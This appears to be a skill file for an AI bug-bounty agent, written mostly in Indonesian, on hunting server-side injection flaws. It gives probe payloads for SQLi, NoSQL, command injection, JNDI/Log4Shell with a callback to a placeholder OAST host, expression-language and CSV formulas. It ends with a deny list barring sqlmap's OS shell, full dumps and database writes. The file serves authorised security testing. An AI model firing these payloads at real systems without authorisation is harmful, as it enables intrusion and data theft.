---
name: bb-hunt-injection
description: SQLi/NoSQLi, OS command & argument injection, JNDI/Log4Shell, expression language (SpEL/OGNL/MVEL), XSLT, CRLF/header, type juggling, email/CSV injection.
---

# Server-side Injection Hunting

## Urutan kerja
1. **Petakan sink** — parameter yang masuk query/command/template/header/parser.
2. **Baseline** — response normal + waktu normal (control).
3. **Probe diferensial** — satu karakter/operator berubah, lihat status/size/time/error.
4. **Eskalasi minimal** — buktikan eksekusi/kebocoran, jangan dump.

## SQLi
- Error-based: `'`, `"`, `')`, `\` → bandingkan error vs control.
- Boolean: `' AND 1=1-- -` vs `' AND 1=2-- -` (size/hash beda).
- Time: `' AND SLEEP(3)-- -` (ukur delta, jangan lebih dari 5s).
- `sqlmap` hanya setelah manual menunjukkan anomali; `--batch --level 1 --risk 1`, **tanpa** `--dump-all`/`--os-shell` (guard blok).
- WAF: lihat `playbooks/web-edge/waf-bypass-techniques/`, tamper scripts.

## NoSQL
- Operator injection: `{"$ne":null}`, `{"$gt":""}`, `{"$regex":"^a"}` pada body JSON.
- Bandingkan login sukses/gagal.

## Command / argument injection
- `;`, `|`, `&&`, `$()`, backtick pada parameter yang diteruskan ke shell.
- Blind: `sleep`, DNS/HTTP OAST via `interactsh-client`.
- Argument injection: opsi tambahan (`--output`, `-o`) tanpa shell.

## JNDI
- `${jndi:ldap://<oast>/a}` di header/parameter yang di-log (Log4Shell family).
- Hanya ke OAST milik sendiri.

## Expression language / XSLT / CRLF
- SpEL `${7*7}`, OGNL `%{7*7}`, MVEL; XSLT `document()`; CRLF `%0d%0a` di header/redirect.
- Type juggling (PHP `0e`, loose compare), email header injection, CSV formula (`=cmd`).

## Gate 0
- Kontrol pembanding wajib: payload yang sama di parameter non-vulnerable.
- Time-based: ulangi 3x, delta konsisten, tanpa beban ke target.
- OAST: callback benar-benar dari target (cek IP/UA/timestamp).

## Tier-2
`playbooks/web-injection/` (semua), `playbooks/web-edge/{waf-bypass-techniques,request-smuggling}/`,
`knowledge/PayloadsAllTheThings/{SQL Injection,NoSQL Injection,Command Injection,LDAP Injection,Type Juggling}/`.

## Jangan
- `--os-shell`, `--dump-all`, DML/DDL ke database target (guard blok; jangan akali).
- Payload time-based besar/paralel yang membebani.
